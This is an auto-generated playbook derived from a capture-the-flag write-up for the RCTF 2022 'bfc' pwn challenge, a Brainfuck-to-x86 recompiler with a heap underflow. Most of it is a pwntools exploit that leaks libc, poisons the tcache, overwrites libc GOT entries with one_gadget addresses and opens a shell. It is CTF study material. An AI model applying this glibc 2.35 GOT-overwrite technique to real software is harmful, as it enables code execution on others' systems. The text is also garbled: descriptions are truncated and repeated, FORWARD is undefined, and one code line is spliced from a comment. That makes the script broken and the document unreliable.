# bfc

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CE5C42B1329D0BE4`
> Repository: nobodyisnobody/write-ups
> Original path: RCTF.2022/pwn/bfc/README.md
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/RCTF.2022/pwn/bfc/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `heap_exploitation`
**Platform:** RCTF.2022
**Difficulty:** 

## Description

here is how the program works: the program allocates an executable zone (of 0x2000 bytes) with mmap, and copy the assembly functions that emulate the brainfuck instructions into it. then it parses all the brainfuck code that we send it, and convert it to x86 call instruction to the corresponding function that emulate it so the produced x86 code looks like a series of call instructions. then at the end of the parsing , the program directly execute the produced x86 code so it's more a recompiler, than an interpreter. So let's have a look to the blackbox that are the assembly functions that emulate each instruction: so, the x86 code is very straight forward. It uses a structure stored in .bss s

## Concept

The vulnerability lies in the bounds checking function, that only check if we pass the upper size limit of chunk (and expand it if it's the case) but it does not check if we pass the lower limit of chunk. so we can say, that we have an heap underflow oob r/w we can read and modify the data that is before our data memory chunk another thing that we will use for exploitation, is the higher bound checking function when we pass the chunk size with the brainfuck ptr, the bound checking function will allocate a chunk of double size, copy old chunk data into it, and free old chunk we will use heavily this mechanism for the exploitation

## Objective

Reproduce the documented solution for bfc and recover the flag.

## Prerequisites

- here is how the program works: the program allocates an executable zone (of 0x2000 bytes) with mmap, and copy the assembly functions that emulate the brainfuck instructions into it. then it parses all the brainfuck code that we send it, and convert it to x86 call instruction to the corresponding function that emulate it so the produced x86 code looks like a series of call instructions. then at the

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- the setup
- code execution inferno
- code execution inferno (command 2)

## Tools

python, pwntools

## Phases

### analysis: the setup

here is how the program works: the program allocates an executable zone (of 0x2000 bytes) with mmap, and copy the assembly functions that emulate the brainfuck instructions into it. then it parses all the brainfuck code that we send it, and convert it to x86 call instruction to the corresponding function that emulate it so the produced x86 code looks like a series of call instructions. then at the end of the parsing , the program directly execute the produced x86 code so it's more a recompiler,

Documented artifact:
; structure pointed by rdi
; offsets:
;    0x0  --> data memory chunk address
;    0x8  --> data memory chunk size
;    0x10 --> actual brainfuck ptr value
;    0x18 --> --x mapped memory chunk containing instructions functions
;    0x20 --> pointer to malloc() function
;    0x28 --> pointer to free() function
;    0x30 --> pointer to memcpy() function
;
; this function check higher bound of data memory chunk, (but not lower bound)
checkbounds:
	mov    rax,QWORD PTR [rdi+0x8]	; data mem size
	mov    rbx,QWORD PTR [rdi+0x10]  ; actual ptr value
	inc    rbx
	cmp    rax,rbx					; check if ptr if eventually bigger then chunk size if incremented
	jg     next
	push   rdi
	mov    rax,QWORD PTR [rdi+0x20]	; malloc function
	mov    rdi,QWORD PTR [rdi+0x8]	; chunk size
	shl    rdi,1					; double the chunk size
	call   rax						; call malloc
	mov    rdi,QWORD PTR [rsp]
	push   rax						; save new chunk addr on stack
	mov    rdx,QWORD PTR [rdi+0x8]		; chunk old size
	mov    r

### analysis: code execution inferno

that plan seems to have emerge from a wicked mind 🙃 .. anyway.. it works..😅 but I lost a lot of time with the code execution at the end of the exploitation when I had the allocation in libc getting code execution with libc-2.35 is not so easy than in older versions most of the classic hooks have been removed, many function pointers are mangled the program ends with _exit() so not exit handlers tricks possible.. so...while disassembling libc_message function , the function that spit out a message

Documented artifact:
=> 0x00007fcba8fb8f67 :	mov    rsi,QWORD PTR [rbp-0x108]
   0x00007fcba8fb8f6e :	mov    rdx,r14
   0x00007fcba8fb8f71 :	add    r15,0x4
   0x00007fcba8fb8f75 :	call   0x7fcba8f853e0  (it's _memcpy, at GOT+0x40

**Expected:** 0xebcf8 execve("/bin/sh", rsi, rdx)
constraints:
  address rbp-0x78 is writable
  [rsi] == NULL || rsi == NULL
  [rdx] == NULL || rdx == NULL

**Fallback:** when malloc or free failed for example, I saw that it calls two functions via libc GOT, and as libc GOT is half RELRO, it is writable, and not mangled of course if you look at libc_message source code in glibc, in sysdeps/posix/libc_fatal.

### analysis: code execution inferno (command 2)

that plan seems to have emerge from a wicked mind 🙃 .. anyway.. it works..😅 but I lost a lot of time with the code execution at the end of the exploitation when I had the allocation in libc getting code execution with libc-2.35 is not so easy than in older versions most of the classic hooks have been removed, many function pointers are mangled the program ends with _exit() so not exit handlers tricks possible.. so...while disassembling libc_message function , the function that spit out a message

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF("bfc")
libc = ELF("./libc.so.6")		# libc 2.35 from ubuntu 22.04

# change -l0 to -l1 for more gadgets
def one_gadget(filename, base_addr=0):
  return [(int(i)+base_addr) for i in subprocess.check_output(['one_gadget', '--raw', '-l1', filename]).decode().split(' ')]

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

host, port = "{target_ip}", "3301"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process([exe.path])

# move backward pointer until we send a zero, restore back content to not overwrite data (8 bytes each time)
def goback(back):
  back = back>>3
  old = p.recv(1)
  p.send('A')
  while (back>0):
    p.send(old)
    old = p.recv(1)
    if (back==1):
      p.send(b'\x00')
    else:
      p.send('A')
    back -=1

# advance pointer until we send a zero, restore back content to not overwrite data (8 bytes each time)
def goforward(amount):
  amount = amount>>3
  old = p.recv(1)
  p.send('A')
  while (amount>0):
    p.send(old)
    old = p.recv(1)
    if (amount==1):
      p.send(b'\x00')
    else:
      p.send('A')
    amount -=1

# BACK function
BACK = '>>>>>>>.,[,>>>>>>>>.,]'

payload = '>'*0x10		# advance to allocate a bigger chunk
payload += '.>.>.>.>.>.>.>'	# leak heap pointer
payload += FORWARD		# advance ptr to allocate a 0x90 size chunk
payload += BACK			# move ptr back until we reach tcache_perthread_struct->counts for 0x90 chunk size
payload += '>'	# set tcache chunk 0x90 size entry to 7

payload += FORWARD		# advance ptr to allocate a 0x100 (0x110 real) sized chunk, it will fre 0x90 chunk (make it goes to unsorted)
payload += BACK			# move ptr back until we reach unsorted libc address of 0x90 freed chunk
payload += '.>'*8		# leak unsorted libcaddress
payload += BACK			# move ptr back until we reach tcache_perthread_struct->counts for 0x200 (0x210 real) chunk size
payload += '>'		# increase tcache_perthread_struct->counts for 0x210 size to 1 
payload += FORWARD		# move ptr forward to next chunk address for chunk size of 0x210 chunks
payload += ',>,>,>,>,>,>,>,>'	# write target address of libc got to next chunk address for chunk size of 0x210 chunks, our target
payload += FORWARD		# advance ptr until it allocate a 0x200 (0x210 real) size chunk
payload += BACK			# go back to beginning of our new chunk in libc got
payload += ',>,>,>,>,>,>,>,>'*12	# overwrite 12 entries of libc cGOT
payload += '>'*0x1c0	# launch last malloc(0x400) that will give us code exec

sla('size of code:', str(len(payload)))
sla('code:', payload)

# get our leak
leak = u64(p.recv(8))
print('leak = '+hex(leak))
heap = (leakcounts for 0x90 chunk size, and set the counts to 7
goforward(0x13738)		# move forward until it allocate a 0x100 (0x110 real) tcache chunk,  0x90 chunk will be freed, and will go to unsorted (as counts==7)
goback(0x128)			# move back ptr to reach unsorted address in 0x90 freed chunk

# get our libc leak
libc.address = u64(p.recv(8))-0x219c00		# calculate libc base
logbase()

onegadgets = one_gadget(libc.path, libc.address)

goback(0x13670)			# move back ptr to reach tcache_perthread_struct->counts for 0x210 (0x210 real) chunk size, and set the counts to 1
goforward(0x130)		# move ptr forward to next chunk address for chunk size of 0x210 chunks
p.send(p64(libc.address+0x219040))	# write target GOT address as next 0x210 chunk address, our target

goforward(0x13700)		# move forward until it allocate a 0x200 (0x210 real) tcache chunk,  it will be allocated in libc GOT
goback(0x140)			# move backward to reach beginning of our new chunk in libc GOT

# gadget to clear rsi,rdx and jump to strlen() via libc got
target = libc.address+0x5bf67
logleak('target', target)
# overwrite 12 GOT entries, 10 first with our one gadget
# 2 last with our gadget in libc that clears rsi and rdx, and jump to strlen (libc.GOT+0x40)
p.send(p64(onegadgets[10])*10+p64(target)*2)

# now we got shell !!!
p.sendline('id;echo "bingo!!!"')

p.interactive()
```

**Expected:** 0xebcf8 execve("/bin/sh", rsi, rdx)
constraints:
  address rbp-0x78 is writable
  [rsi] == NULL || rsi == NULL
  [rdx] == NULL || rdx == NULL

**Fallback:** when malloc or free failed for example, I saw that it calls two functions via libc GOT, and as libc GOT is half RELRO, it is writable, and not mangled of course if you look at libc_message source code in glibc, in sysdeps/posix/libc_fatal.

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `RCTF.2022/pwn/bfc/README.md`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/RCTF.2022/pwn/bfc/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
